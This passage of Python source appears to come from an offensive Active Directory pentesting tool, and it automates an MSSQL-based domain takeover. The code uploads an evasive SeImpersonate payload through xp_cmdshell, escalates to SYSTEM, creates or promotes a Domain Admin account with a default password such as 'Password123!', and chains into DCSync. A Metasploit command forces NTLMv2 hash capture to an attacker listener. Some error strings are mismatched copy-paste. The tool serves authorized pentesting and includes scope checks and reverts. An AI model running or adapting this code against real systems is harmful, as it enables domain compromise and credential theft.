        member=admin_username,
        pdc_host=pdc_host,
    )


def _created_local_admin_store_host(host: str, host_fqdn: str = "") -> str:
    """The host key a member's created local administrator is stored under (shared seam)."""
    from adscan_internal.services.created_local_admin_credential import (  # noqa: PLC0415
        created_local_admin_store_host,
    )

    return created_local_admin_store_host(host, host_fqdn)


def _store_escalated_admin_credential(
    shell: MssqlShell,
    *,
    domain: str,
    username: str,
    password: str,
    is_dc: bool,
    created: bool,
    host: str,
    host_fqdn: str = "",
    pdc_ip: str | None = None,
    trusted_manual_validation: bool = False,
    force_recheck_user_privs: bool = False,
) -> None:
    """Store the escalation's account in the store its scope names (one decision).

    The scope is the CREATOR's own decision (``is_dc``, resolved once by the
    escalation from the domain-controller topology) and is never derived a
    second time here:

    * **Domain controller**: ``net user`` there writes the DOMAIN database, so
      the account is a domain account and a domain credential, verified against
      the domain as before.
    * **Member server, account created by ADscan**: the account exists only in
      that host's SAM. It is a LOCAL credential of that host
      (``local_credentials[host][smb]``): filed as a domain credential it was
      verified against a domain controller that has no such account. It is
      confirmed by ONE sign-in to the host as a local account, stored without a
      reuse sweep (ADscan chose the password, so it is valid nowhere else), and
      becomes the route's own local material through the credential seam.
    * **Member server, existing account promoted**: that account is a domain
      account whose credential is in the store; it stays a domain credential.
    """
    if is_dc or not created:
        shell.add_credential(
            domain,
            username,
            password,
            # A domain credential either way; off a domain controller the host is
            # only the label of the member it was promoted on.
            scope="domain",
            host=None if is_dc else host,
            pdc_ip=pdc_ip,
            prompt_for_user_privs_after=True,
            credential_origin="mssql_seimpersonate",
            trusted_manual_validation=trusted_manual_validation,
            force_recheck_user_privs=force_recheck_user_privs,
        )
        return

    from adscan_internal.services.created_local_admin_credential import (  # noqa: PLC0415
        store_created_local_admin_credential,
    )

    store_created_local_admin_credential(
        shell,
        domain=domain,
        username=username,
        password=password,
        host=host,
        host_fqdn=host_fqdn,
        # A host this vantage cannot reach (the caller already established it)
        # is not signed in to: the account is stored as created, unconfirmed.
        sign_in=not trusted_manual_validation,
    )


def _defer_mssql_account_revert_to_route_end(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    admin_username: str,
    is_dc: bool,
    revert: "Callable[[], None]",
    change_id: str | None = None,
) -> bool:
    """Defer the minted-account revert to route end when inside an attack route.

    Returns ``True`` after scheduling the revert for the end of the current route and
    recording the account as the route's own material (so the actor resolver prefers
    it over another route's ticket); ``False`` when there is no active route and the
    caller must revert now. Never raises — on any failure it returns ``False`` so the
    account is reverted at step end (the safe default).
    """
    try:
        from adscan_internal.services.attack_path_execution_run import (  # noqa: PLC0415
            get_active_execution_run,
        )

        run = get_active_execution_run(shell)
        if run is None:
            return False
        from adscan_core.reporting.route_step_actor import (  # noqa: PLC0415
            route_key_for_record,
        )
        from adscan_internal.services.route_artifact_registry import (  # noqa: PLC0415
            MATERIAL_DOMAIN_CREDENTIAL,
            MATERIAL_LOCAL_CREDENTIAL,
            record_route_material,
            register_route_deferred_revert,
        )

        record_route_material(
            shell,
            kind=MATERIAL_DOMAIN_CREDENTIAL if is_dc else MATERIAL_LOCAL_CREDENTIAL,
            principal=admin_username,
            host="" if is_dc else host,
            scope="domain" if is_dc else "local",
            route_key=route_key_for_record(getattr(run, "summary", None) or {}),
            created=True,
        )
        register_route_deferred_revert(
            shell,
            key=f"mssql-escalation:{str(admin_username).strip().lower()}@{host}",
            description=(
                "MSSQL SYSTEM-escalation created/promoted administrator "
                f"{str(admin_username).strip()}"
            ),
            revert=revert,
            change_ids=(change_id,) if change_id else (),
        )
        return True
    except Exception as exc:  # noqa: BLE001 - on any failure, revert now (safe default)
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False


def _auto_revert_minted_account(
    shell: MssqlShell,
    *,
    backend: Any,
    domain: str,
    host: str,
    admin_username: str,
    admin_password: str,
    ledger: Any = None,
    change_id: str | None = None,
    mode: str = "created",
    already_member: bool = False,
    pdc_host: str | None = None,
    scope: str = "local",
    kdc_ip: str | None = None,
) -> None:
    """Roll back the post-ex change after the credential pipeline finishes.

    Mode-aware and SAFETY-CRITICAL, and every undo goes through the shared
    revert precedence (client cleanup account, verified privileged credential,
    then the minted or promoted account itself), each attempt recorded and
    settled ``reverted_confirmed`` only on a confirming re-read:

      ``mode == "created"`` (a brand-new account was minted): delete it without
        relying on a SQL sysadmin login. Domain scope (DC): native LDAP delete,
        then SAMR on the DC. Local scope (member server): SAMR on the host.

      ``mode == "promoted"`` (an already-controlled EXISTING user was added to
        Domain Admins): NEVER delete the user, it predates ADscan. Remove ONLY
        the Administrators membership ADscan added, and only when
        ``already_member`` is False. When it is True the user was a Domain Admin
        before ADscan touched it: ADscan changed nothing, so the record is
        discarded and nothing is undone.

    Loud on failure: a created account must never be left behind silently, and a
    membership ADscan added must be removed or disclosed.
    """
    from adscan_internal.services.cleanup_verification import (  # noqa: PLC0415
        VERIFY_ACCOUNT_DELETED,
        VERIFY_GROUP_MEMBERSHIP,
    )
    from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
        KIND_CCACHE,
        KIND_NT_HASH,
        KIND_PASSWORD,
        ROLE_CREATOR,
        RevertCandidate,
        run_revert_with_precedence,
    )

    _ = backend  # retained for signature/call-site compatibility; no longer used
    marked = mark_sensitive(admin_username, "user")
    marked_host = mark_sensitive(host, "hostname")
    marked_domain = mark_sensitive(domain, "domain")
    is_domain_scope = str(scope or "").strip().lower() == "domain"

    if mode == "promoted" and already_member:
        print_info(
            f"Revert: {marked} was already a Domain Admin in {marked_domain} "
            "before this operation; leaving its membership untouched."
        )
        if ledger is not None and change_id:
            try:
                ledger.discard_change(change_id)
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        return

    if mode == "promoted":
        print_info(
            f"Revert: removing {marked} from the domain's Administrators in {marked_domain} "
            "(the existing account itself is preserved)..."
        )

        def _attempt(candidate: Any) -> tuple[bool, str | None]:
            return _remove_da_membership_as(
                shell,
                candidate,
                domain=domain,
                pdc_host=pdc_host or host,
                admin_username=admin_username,
            )

        verification = VERIFY_GROUP_MEMBERSHIP
        # The directory's own name when it was read, else the group's SID
        # (Remove-ADGroupMember accepts a SID as -Identity in any language).
        da_manual_identity = _dc_escalation_group(shell, domain).manual_identity
        manual = (
            f'Remove-ADGroupMember -Identity "{da_manual_identity}" '
            f"-Members '{admin_username}' -Confirm:$false"
        )
        description = "Administrators membership removal"
    else:
        print_info(f"Auto-revert: removing the minted account {marked} on {marked_host}...")

        def _attempt(candidate: Any) -> tuple[bool, str | None]:
            return _delete_minted_account_as(
                shell,
                candidate,
                domain=domain,
                host=host,
                admin_username=admin_username,
                scope=scope,
                kdc_ip=kdc_ip,
            )

        verification = VERIFY_ACCOUNT_DELETED
        manual = (
            f'Remove-ADUser -Identity "{admin_username}" -Confirm:$false'
            if is_domain_scope
            else f"Remove-LocalUser -Name '{admin_username}' (on {host})"
        )
        description = "Minted account deletion"

    minted_is_ticket = _classify_minted_secret_kind(admin_password) == "ccache"
    result = run_revert_with_precedence(
        shell,
        ledger=ledger,
        change_id=change_id,
        domain=domain,
        purpose="mssql_postex_account",
        revert_and_confirm=_attempt,
        verification_method=verification,
        manual_instructions=manual,
        object_dn=admin_username,
        creator_username="" if minted_is_ticket else admin_username,
        creator_secret="" if minted_is_ticket else admin_password,
        creator_domain=domain,
        extra_before_creator=(
            [
                RevertCandidate(
                    role=ROLE_CREATOR,
                    username=admin_username,
                    domain=domain,
                    secret=admin_password,
                    kind=KIND_CCACHE,
                )
            ]
            if minted_is_ticket
            else []
        ),
        supported_kinds=(KIND_PASSWORD, KIND_NT_HASH, KIND_CCACHE),
        description=description,
    )
    if result.confirmed:
        print_success(
            f"{description} confirmed for {marked}: the environment is back to its prior state."
        )
        return
    print_warning(
        f"Auto-revert could NOT confirm the {description.lower()} for {marked}. "
        "It is disclosed in the environment-change ledger for manual cleanup "
        f"(adscan mssql takeover {host} --revert)."
    )

def _default_minted_identity(
    shell: MssqlShell, *, domain: str, username: str, password: str
) -> tuple[str, str]:
    """Generate a recognizable timestamped name + a policy-compliant password.

    Thin wrapper over the shared
    :func:`adscan_internal.services.exploitation.minted_account_identity.default_minted_identity`
    (single source of truth; reused by the RBCD relay verb). Kept as a
    module-local name so existing callers and tests inside ``mssql`` keep
    working unchanged.
    """
    from adscan_internal.services.exploitation.minted_account_identity import (  # noqa: PLC0415
        default_minted_identity,
    )

    return default_minted_identity(
        shell, domain=domain, username=username, password=password
    )


def _prompt_minted_account_identity(
    shell: MssqlShell, *, default_username: str, default_password: str
) -> tuple[str, str]:
    """Let the operator review/override the minted account name + password.

    Thin wrapper over the shared
    :func:`adscan_internal.services.exploitation.minted_account_identity.prompt_minted_account_identity`.
    Non-interactive runs auto-resolve to the defaults (never blocks CI).
    """
    from adscan_internal.services.exploitation.minted_account_identity import (  # noqa: PLC0415
        prompt_minted_account_identity,
    )

    return prompt_minted_account_identity(
        shell, default_username=default_username, default_password=default_password
    )


def _select_takeover_da_target(
    shell: MssqlShell,
    *,
    domain: str,
    fallback_username: str,
    fallback_password: str,
) -> tuple[bool, str, str, bool] | None:
    """Choose how to escalate to Domain Admin on a DC takeover.

    Presents a two-way operator choice (mirrors the HasSession flow):

      * Create a brand-new domain account, then add it to the domain's Administrators.
      * Promote an already-controlled existing domain user to the domain's Administrators.

    Returns a tuple ``(create_new, admin_username, admin_password,
    already_member)`` or ``None`` when the operator cancels. Non-interactive
    runs auto-resolve to create-new (preserving the legacy behavior).

    ``already_member`` is meaningful only for the promote path: it records
    whether the selected user was ALREADY a Domain Admin before this operation,
    so the mode-aware revert can restore the exact prior state (never removing a
    pre-existing membership).
    """
    from adscan_core.interaction import is_non_interactive  # noqa: PLC0415

    # Non-interactive (or no selection UI) → preserve legacy create-new behavior.
    if is_non_interactive(shell) or not hasattr(shell, "_questionary_select"):
        return True, fallback_username, fallback_password, False

    options = [
        "Create a new domain account, then add it to the domain's Administrators (Recommended)",
        "Add an already-controlled domain user to the domain's Administrators",
        "Cancel",
    ]
    choice = _prompt_events.ask_as("mssql.select_takeover_da_target.mssql_takeover_domain_admin", shell._questionary_select)(
        "MSSQL takeover — Domain Admin escalation mode:",
        options,
        default_idx=0,
    )
    if choice is None or choice >= len(options) - 1:
        return None
    if choice == 0:
        return True, fallback_username, fallback_password, False

    # ── Promote an existing already-controlled domain user ───────────────────
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        get_owned_domain_usernames,
    )

    owned_users = get_owned_domain_usernames(shell, domain)
    selected_user = ""
    if owned_users:
        sel_options = owned_users + ["Enter username", "Cancel"]
        sel_idx = _prompt_events.ask_as("mssql.select_takeover_da_target.select_controlled_domain_user", shell._questionary_select)(
            "Select the controlled domain user to add to the domain's Administrators:",
            sel_options,
            default_idx=0,
        )
        if sel_idx is None or sel_idx >= len(sel_options) - 1:
            return None
        if sel_idx == len(sel_options) - 2:
            from adscan_core.output import prompt_ask  # noqa: PLC0415

            selected_user = (
                _prompt_events.ask_as("mssql.select_takeover_da_target.existing_domain_username", prompt_ask)("Existing domain username", default="") or ""
            ).strip()
        else:
            selected_user = sel_options[sel_idx]
    else:
        from adscan_core.output import prompt_ask  # noqa: PLC0415

        selected_user = (
            _prompt_events.ask_as("mssql.select_takeover_da_target.existing_domain_username_2", prompt_ask)("Existing domain username", default="") or ""
        ).strip()

    if not selected_user:
        print_warning("No existing user selected — cancelling takeover.")
        return None

    # Reuse the credential we already hold for this user (password or hash) —
    # never prompt for or generate one.
    domains_data = getattr(shell, "domains_data", None) or {}
    stored_creds = (domains_data.get(domain) or {}).get("credentials") or {}
    secret = stored_creds.get(selected_user)
    if secret is None:
        # Case-insensitive fallback lookup.
        for stored_user, stored_secret in stored_creds.items():
            if str(stored_user).strip().lower() == selected_user.strip().lower():
                selected_user = str(stored_user)
                secret = stored_secret
                break
    if secret is None:
        print_warning(
            f"No stored credential found for {mark_sensitive(selected_user, 'user')} "
            f"in {mark_sensitive(domain, 'domain')} — cannot promote it. Cancelling."
        )
        return None

    # SAFETY: determine whether the user is ALREADY a Domain Admin BEFORE we add
    # it. The mode-aware revert reads this to avoid removing a pre-existing
    # membership. An inconclusive probe (``None``) is treated conservatively as
    # "already a member" so revert never strips a membership we cannot prove we
    # added.
    already_member = True
    try:
        from adscan_internal.services.native_group_membership import (  # noqa: PLC0415
            is_principal_member_of_rid_native,
        )

        probe = is_principal_member_of_rid_native(
            shell,
            domain,
            selected_user,
            544,
            exact_sid="S-1-5-32-544",
            operation_name="MSSQL takeover pre-add Administrators membership check",
        )
        if probe is None:
            print_warning(
                f"Could not confirm whether {mark_sensitive(selected_user, 'user')} is "
                "already in the domain's Administrators; revert will NOT remove the membership to avoid "
                "corrupting prior state."
            )
            already_member = True
        else:
            already_member = bool(probe)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        already_member = True

    return False, str(selected_user), str(secret), already_member


def run_mssql_takeover(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    admin_username: str = "test",
    admin_password: str = "Password123!",
    revert: bool = False,
    no_revert: bool = False,
) -> bool:
    """SeImpersonate→SYSTEM via Stealth Payload v3 (``adscan mssql takeover``).

    Replaces the old SigmaPotato/ps-encoder.py flow with the native
    :class:`SeImpersonateOrchestrator` pipeline:

        1. AV/EDR fingerprint via aiosmb (SMB registry probe + pipe enum).
        2. Defensive-posture-aware payload selection (OPEN/STANDARD/HARDENED/PARANOID).
        3. Build: SysWhispers4 stubs → mingw cross-compile → donut wrap → XOR encrypt.
        4. Upload ``adscan_potato.exe`` in base64 chunks via ``xp_cmdshell``.
        5. Execute → parse ``ADSCAN_POTATO_SUCCESS`` sentinel.
        6. Proof collection + outcome card with mandatory revert reminder.
    """
    from adscan_internal.services.exploitation.seimpersonate import (
        SeImpersonateOrchestrator,
    )
    from adscan_internal.integrations.mssql import ImpacketMSSQLBackend
    from adscan_internal.models.domain import resolve_dc_ip
    from adscan_internal.services.smb_transport import SMBConfig

    marked_host = mark_sensitive(host, "hostname")
    if revert:
        print_info(f"Reverting takeover on {marked_host}...")
    else:
        print_info(f"Starting MSSQL takeover on {marked_host}...")

    _kdc_host = resolve_dc_ip(
        (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    )
    # Kerberos-first, posture-aware NTLM fallback (SSOT) — sticky on the backend
    # so an SPN-less instance still self-heals over NTLM. No-op for a plain
    # password / NT hash or when NTLM is known-blocked by posture.
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )

    _ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=password,
        password=password,
    )
    backend = ImpacketMSSQLBackend(
        host=host,
        domain=domain,
        kdc_host=_kdc_host,
        ntlm_fallback_secret=_ntlm_fallback_secret,
    )

    # Domain-Controller detection — computed UP FRONT so the escalation-mode
    # choice and the identity prompt below can depend on it. When the SQL host
    # IS the DC, ``net user``/``net group`` operate on the DOMAIN database, so
    # the escalated account is a DOMAIN account added to the domain's Administrators and the
    # credential is registered as a DOMAIN credential. Compare the target host
    # against the resolved DC FQDN/IP.
    from adscan_internal.models.domain import resolve_dc_fqdn  # noqa: PLC0415

    _domain_record = (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    _dc_fqdn = str(resolve_dc_fqdn(_domain_record, target_domain=domain) or "").lower()
    _host_l = str(host or "").lower()
    is_dc = bool(_host_l) and (
        _host_l == _dc_fqdn
        or (bool(_kdc_host) and _host_l == str(_kdc_host).lower())
        or (bool(_dc_fqdn) and _host_l.split(".", 1)[0] == _dc_fqdn.split(".", 1)[0])
    )

    # Escalation mode. ``create_new`` mints a brand-new account; ``promoted``
    # adds an already-controlled existing user to the domain's Administrators (DC path only,
    # less noisy). ``already_member`` records whether a promoted user was a
    # Domain Admin before this operation — read by the mode-aware revert.
    create_new = True
    already_member = False
    if not revert:
        # Resolve the create-new default identity once (recognizable,
        # policy-compliant; operator-overridable) — used for the create path.
        if admin_username == "test" and admin_password == "Password123!":
            _gen_name, _gen_pw = _default_minted_identity(
                shell, domain=domain, username=username, password=password
            )
        else:
            _gen_name, _gen_pw = admin_username, admin_password

        if is_dc:
            selection = _select_takeover_da_target(
                shell,
                domain=domain,
                fallback_username=_gen_name,
                fallback_password=_gen_pw,
            )
            if selection is None:
                print_info("MSSQL takeover cancelled by operator.")
                return
            create_new, admin_username, admin_password, already_member = selection
            if create_new:
                # Let the operator review/override the minted identity.
                admin_username, admin_password = _prompt_minted_account_identity(
                    shell,
                    default_username=admin_username,
                    default_password=admin_password,
                )
        else:
            # Member server: create-new only (no Administrators promotion path).
            admin_username, admin_password = _prompt_minted_account_identity(
                shell, default_username=_gen_name, default_password=_gen_pw
            )

    # Build an SMB config for the AV/EDR fingerprint (best-effort, informational).
    smb_config = None
    try:
        smb_config = SMBConfig(  # pylint: disable=unexpected-keyword-arg
            target_ip=host,
            domain=domain,
            username=username,
            password=password if not is_hash_authentication(password) else None,
            nthash=password if is_hash_authentication(password) else None,
            use_kerberos=str(password).lower().endswith(".ccache"),
        )
    except Exception as exc:  # noqa: BLE001
        print_info_debug(
            f"[mssql_takeover] SMB config failed: {exc} — fingerprint skipped"
        )

    orchestrator = SeImpersonateOrchestrator(shell)

    # Capture starting identity from a quick whoami via xp_cmdshell.
    target_identity = ""
    try:
        id_result = backend.execute_command(
            domain=domain,
            username=username,
            secret=password,
            command="whoami",
            host=host,
            timeout=15,
        )
        if id_result.stdout_lines:
            target_identity = id_result.stdout_lines[0].strip()
    except Exception:  # noqa: BLE001
        pass

    outcome = orchestrator.run(
        mssql_backend=backend,
        smb_config=smb_config,
        domain=domain,
        username=username,
        secret=password,
        admin_username=admin_username,
        admin_password=admin_password,
        host=host,
        is_dc=is_dc,
        create_user=create_new,
        target_identity=target_identity,
        revert=revert,
    )

    if outcome.success and not revert:
        mode = "created" if create_new else "promoted"
        # Track the change in the env-change ledger for crash-safe rollback,
        # then run the credential pipeline, then auto-revert. The ledger detail
        # carries the mode + already_member so a crash-recovery sweep picks the
        # same safe revert action.
        ledger = ledger_or_warn(shell)
        change_id = None
        if ledger is not None:
            try:
                change_id = ledger.register_change(
                    kind="mssql_postex_account",
                    domain=domain,
                    target=host,
                    detail={
                        "account": admin_username,
                        "scope": "domain" if is_dc else "local",
                        "group": _escalation_group_name(shell, domain, is_dc=is_dc),
                        "mode": mode,
                        "already_member": already_member,
                    },
                    method=(
                        "mssql_seimpersonate_mint"
                        if create_new
                        else "mssql_seimpersonate_promote"
                    ),
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        # Hand the credential to the NORMAL credential pipeline via
        # add_credential — never the registry-dump follow-up. add_credential
        # stores the credential and runs the right follow-ups itself:
        #   DC     -> host=None => DOMAIN credential; the pipeline detects the
        #             Domain-Admin status and drives DCSync / flag collection.
        #             (Dumping SAM/LSA on a DC we already own as DA is pointless.)
        #   Member -> host=host => LOCAL credential; the pipeline decides the
        #             appropriate local follow-ups.
        # For a promoted EXISTING user, force a privilege re-check: the user was
        # likely assessed earlier this session (it is already in our credential
        # store), and only a forced re-enumeration surfaces its new Domain-Admin
        # status → DCSync / flag follow-ups.
        try:
            _store_escalated_admin_credential(
                shell,
                domain=domain,
                username=admin_username,
                password=admin_password,
                is_dc=is_dc,
                created=create_new,
                host=host,
                host_fqdn=host if "." in str(host or "") else "",
                pdc_ip=_kdc_host or None,
                force_recheck_user_privs=not create_new,
            )
        finally:
            # Rollback of the created/promoted SYSTEM-escalation account. When this
            # escalation is a step of an attack route, the account is the credential a
            # LATER step of the route authenticates as (a DCSync / DumpLSA drawn as a
            # separate step since bd0152ab2), so it is reverted at the END OF THE
            # ROUTE, not here, and recorded as the route's own material — the same rule
            # as ScheduledTask and GPOImmediateTask. Outside a route the inline
            # credential pipeline already consumed it, so it reverts now. Disable with
            # ``no_revert`` for engagements that deliberately keep the change.
            if not no_revert:
                def _revert_minted_account_now() -> None:
                    _auto_revert_minted_account(
                        shell,
                        backend=backend,
                        domain=domain,
                        host=host,
                        admin_username=admin_username,
                        admin_password=admin_password,
                        ledger=ledger,
                        change_id=change_id,
                        mode=mode,
                        already_member=already_member,
                        pdc_host=_kdc_host or host,
                        scope="domain" if is_dc else "local",
                        kdc_ip=_kdc_host or None,
                    )

                if not _defer_mssql_account_revert_to_route_end(
                    shell,
                    domain=domain,
                    host=host,
                    admin_username=admin_username,
                    is_dc=is_dc,
                    revert=_revert_minted_account_now,
                    change_id=change_id,
                ):
                    _revert_minted_account_now()

    # Report whether this run actually escalated, so callers can gate follow-ups
    # (e.g. the filesystem search) on whether SYSTEM/DA access was obtained. A
    # revert run or a failed escalation returns False.
    return bool(outcome.success and not revert)


def ask_for_mssql_access(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    workflow_intent: str = "default",
) -> None:
    """Ask user if they want to run the MSSQL post-auth workflow."""
    if (
        ensure_host_bound_workflow_target_viable(
            shell,
            domain=domain,
            target_host=host,
            workflow_label="MSSQL access workflow",
            service="mssql",
            resume_after_pivot=True,
        )
        is None
    ):
        return
    marked_host = mark_sensitive(host, "hostname")
    marked_user = mark_sensitive(username, "user")
    if is_non_interactive(shell):
        # Money-path pivot: in an autonomous engagement (adscan ci / web-PoV) the
        # MSSQL post-auth workflow auto-RUNS, mirroring the poisoning auto-launch
        # doctrine — the client engaged for an active pentest. Declining it by
        # default capped ADscan at foothold whenever MSSQL is the pivot (observed
        # on HTB Manager: operator:operator reached, then the whole
        # xp_dirtree→backup→raven→ESC7 chain skipped because this one gate said No).
        proceed = True
        print_info_debug(
            f"[mssql] Non-interactive; auto-running the MSSQL post-auth workflow "
            f"on {host} with {username}."
        )
    else:
        proceed = _prompt_events.ask_as("mssql.mssql_access", confirm_ask)(
            "Do you want to run the MSSQL post-auth workflow on "
            f"{marked_host} with {marked_user}?",
            default=True,
        )
    if proceed:
        run_mssql_postauth_workflow(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            workflow_intent=workflow_intent,
        )


def ask_for_mssql_impersonate(
    shell: MssqlShell, *, domain: str, host: str, username: str, password: str
) -> bool:
    """Ask user if they want to exploit SeImpersonate on the target host.

    Returns whether the escalation actually succeeded — ``False`` when the
    operator declines or the escalation fails — so callers can fall back.
    """
    marked_host = mark_sensitive(host, "hostname")
    print_warning(
        "This exploit adds a new local administrator account to the target host. "
        "Revert after the engagement."
    )
    if _prompt_events.ask_as("mssql.mssql_impersonate", Confirm.ask)(
        f"Exploit SeImpersonatePrivilege on {marked_host} and escalate to SYSTEM?",
        default=False,
    ):
        return bool(shell.mssql_impersonate(domain, host, username, password))
    return False


def ask_for_mssql_steal(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    islocal: str,
) -> None:
    """Ask user if they want to attempt to steal NTLMv2 hash via MSSQL."""
    marked_username = mark_sensitive(username, "user")
    marked_host_steal = mark_sensitive(host, "hostname")
    _opsec_body = RichText.assemble(
        ("OPSEC: ", f"bold {_COLOR_AMBER}"),
        (
            "This technique forces the SQL Server service account to authenticate ",
            _COLOR_MUTED,
        ),
        (
            "to your listener via UNC path injection (xp_dirtree / xp_fileexist).\n",
            _COLOR_MUTED,
        ),
        ("It generates the following Windows events on the target:\n", _COLOR_MUTED),
        ("  4624  Logon (Network, Type 3)\n", f"bold {_COLOR_STEEL}"),
        (
            "  4625  Logon failure (if hash is not relayed in time)\n",
            f"bold {_COLOR_STEEL}",
        ),
        ("\nCaptures the NTLMv2 challenge-response for ", _COLOR_MUTED),
        (mark_sensitive(username, "user"), f"bold {_COLOR_STEEL}"),
        (" on ", _COLOR_MUTED),
        (marked_host_steal, f"bold {_COLOR_STEEL}"),
        (
            ".\nEnsure your listener (Responder/ntlmrelayx) is running before confirming.",
            _COLOR_MUTED,
        ),
    )
    print_panel(
        _opsec_body,
        title=RichText.assemble(
            (" UNC Path Injection ", f"bold black on {_COLOR_AMBER}"),
            ("  NTLMv2 capture via MSSQL", _COLOR_MUTED),
        ),
        border_style=_COLOR_AMBER,
        box=_BOX_ROUNDED,
        padding=(1, 2),
    )
    if _prompt_events.ask_as("mssql.mssql_steal", Confirm.ask)(
        f"Trigger NTLMv2 capture for {marked_username} on {marked_host_steal}?",
        default=False,
    ):
        shell.mssql_steal_ntlmv2(domain, host, username, password, islocal)


def run_mssql_steal_ntlmv2(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    islocal: str,
) -> None:
    """Steal NTLMv2 hash via MSSQL using Metasploit."""
    marked_username = mark_sensitive(username, "user")
    marked_password = mark_sensitive(password, "password")
    marked_host = mark_sensitive(host, "hostname")
    # The module below is a child process pointed at the SQL host: the host is
    # asked of the engagement scope here, before a callback address is worked
    # out for it or the child is started.
    from adscan_internal.services.engagement_scope_targets import (  # noqa: PLC0415
        subprocess_host_in_scope,
    )

    if not subprocess_host_in_scope(
        shell,
        host,
        surface="mssql_ntlm_capture",
        what="SQL Server NTLM capture",
        domain=str(domain or "").strip() or None,
    ):
        return
    # The SQL host connects back to us: advertise the address that reaches it
    # (declared > egress > route > interface guess), not a startup-interface IP.
    from adscan_internal.services.listener_ip import (  # noqa: PLC0415
        resolve_listener_ip,
    )

    listener_selection = resolve_listener_ip(shell, target=host)
    if not listener_selection.resolved:
        print_error(listener_selection.failure_message())
        return
    command = (
        f"msfconsole -x 'use auxiliary/admin/mssql/mssql_ntlm_stealer;"
        f"set username {marked_username};"
        f"set password {marked_password};"
        f"set RHOSTS {marked_host};"
        f"set USE_WINDOWS_AUTHENT {islocal};"
        f"set smbproxy {listener_selection.ip};"
        f"run;exit'"
    )
    print_info(
        f"Triggering UNC path injection on {marked_host} "
        f"to capture NTLMv2 hash for {marked_username}."
    )
    execute_mssql_steal_ntlmv2(shell, command)


def do_mssql_steal_ntlmv2(shell: MssqlShell, args: str) -> None:
    """CLI handler for mssql_steal_ntlmv2 command.

    Steals the NTLMv2 hash of the specified user in the given domain and host,
    using the SeImpersonate vulnerability in MSSQL.

    Args:
        shell: The shell instance
        args: Space-separated string containing:
            - domain (str) - The domain name.
            - host (str) - The name or IP address of the host.
            - username (str) - The username to authenticate with MSSQL.
            - password (str) - The password for the specified username.
            - islocal (str) - If "true", the script will attempt to use local
              Windows Authentication credentials to access MSSQL. If "false",
              the script will prompt the user for credentials.

    The function prepares and executes a series of commands to steal the NTLMv2
    hash of the specified user on the target host using the SeImpersonate
    privilege. Upon successful execution, the NTLMv2 hash is printed to the console.
    """
    args_list = args.split()
    if len(args_list) != 5:
        print_warning(
            "Usage: mssql_steal_NTLMv2 <domain> <host> <username> <password> <islocal>"
        )
        return
    domain = args_list[0]
    host = args_list[1]
    username = args_list[2]
    password = args_list[3]
    islocal = args_list[4]
    shell.mssql_steal_ntlmv2(domain, host, username, password, islocal)


def do_mssql_impersonate(shell: MssqlShell, args: str) -> None:
    """CLI handler for mssql_impersonate command.

    Adds a local admin user to the target host using MSSQL.

    Args:
        shell: The shell instance
        args: Space-separated string containing:
            - domain (str) - The domain name.
            - host (str) - The name or IP address of the host.
            - username (str) - The username to authenticate with MSSQL.
            - password (str) - The password for the specified username.

    The function constructs a command to add a local admin user to the target
    host using MSSQL and starts a thread to execute this command.
    """
    args_list = args.split()
    if len(args_list) != 4:
        print_warning("Usage: mssql_impersonate <domain> <host> <username> <password>")
        return
    domain = args_list[0]
    host = args_list[1]
    username = args_list[2]
    password = args_list[3]
    shell.mssql_impersonate(domain, host, username, password)


def execute_mssql_steal_ntlmv2(shell: MssqlShell, command: str) -> None:
    """Execute Metasploit command to steal NTLMv2 hash via MSSQL."""
    try:
        completed_process = shell.run_command(command, timeout=300)

        if completed_process and completed_process.stdout:
            for line_content in completed_process.stdout.splitlines():
                output_str = line_content.strip()
                print_info(output_str)
                if "completed" in output_str:
                    print_success("Exploit executed successfully")
                    break

        if completed_process and completed_process.returncode == 0:
            print_success("Process completed successfully.")
        else:
            print_error("Exploit failed or process terminated with errors.")
            if completed_process and completed_process.stderr:
                print_error(f"Details: {completed_process.stderr.strip()}")
            elif (
                completed_process
                and completed_process.stdout
                and "completed" not in completed_process.stdout
            ):
                print_error(f"Details: {completed_process.stdout.strip()}")
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error executing Metasploit.")
        print_exception(show_locals=False, exception=e)


def execute_mssql_check_impersonate(
    shell: MssqlShell,
    *,
    command: str,
    domain: str,
    host: str,
    username: str,
    password: str,
) -> None:
    """Execute command to check for SeImpersonatePrivilege via MSSQL."""
    try:
        completed_process = shell.run_command(command, timeout=300)
        if completed_process and completed_process.returncode == 0:
            output_str = strip_ansi_codes(completed_process.stdout or "")
            if "SeImpersonatePrivilege" in output_str:
                marked_username = mark_sensitive(username, "user")
                marked_host = mark_sensitive(host, "hostname")
                print_success(
                    f"User {marked_username} with SeImpersonatePrivilege detected on host {marked_host}"
                )
                ask_for_mssql_impersonate(
                    shell,
                    domain=domain,
                    host=host,
                    username=username,
                    password=password,
                )
            else:
                print_error("Exploit failed to find SeImpersonatePrivilege.")
                if completed_process.stderr:
                    print_error(f"Details: {completed_process.stderr.strip()}")
        else:
            error_message = (
                strip_ansi_codes(completed_process.stderr or "").strip()
                if completed_process and completed_process.stderr
                else strip_ansi_codes(completed_process.stdout or "").strip()
                if completed_process and completed_process.stdout
                else ""
            )
            print_error(
                f"Command execution failed: {error_message if error_message else 'No error details'}"
            )
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error executing zerologon-exploit.py.")
        print_exception(show_locals=False, exception=e)


def execute_mssql_impersonate(
    shell: MssqlShell, *, command: str, domain: str, host: str
